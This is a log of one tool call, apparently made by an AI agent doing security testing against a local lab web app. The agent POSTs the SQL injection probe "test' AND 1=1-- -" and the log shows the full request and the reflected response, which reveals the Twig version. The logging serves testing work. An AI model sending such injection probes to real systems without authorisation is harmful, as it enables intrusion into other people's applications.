# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Call ID**: 3IlQR1BAUwyDyHjkHVWQc4UR5F2

## Parameters

Parameter generation took **5.13s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:8080/",
    "method": "POST",
    "post-params": "name=test' AND 1=1-- -",
    "timeout": 10,
    "show-request": "yes"
  }
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=test' AND 1=1-- -
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/)
[info] request packet (265 bytes):
POST / HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 26
Content-Type: application/x-www-form-urlencoded

name=test%27+AND+1%3D1--+-
[info] remote 127.0.0.1:8080 is open
[info] dns: 298ns, connect: 246.831µs, server: 36.07935ms, total: 36.906994ms
[info] response: HTTP/1.1 200 OK (body size: 190)
[info] request packet [size:265] saved to /home/djx/yakit-projects/temp/http-request-1790961369.txt
[info] response packet [size:388] saved to /home/djx/yakit-projects/temp/http-response-950431849.txt
[info] response packet (388 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:11:12 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 190

<strong>test' AND 1=1-- - is in stock! Come back and test another one. </strong><br/>Twig version: 1.19.0<br/>Loaded extension: core, escaper, optimizer<br/><br/><a href="index.php">Back</a>
``````````

## STDERR

(empty)
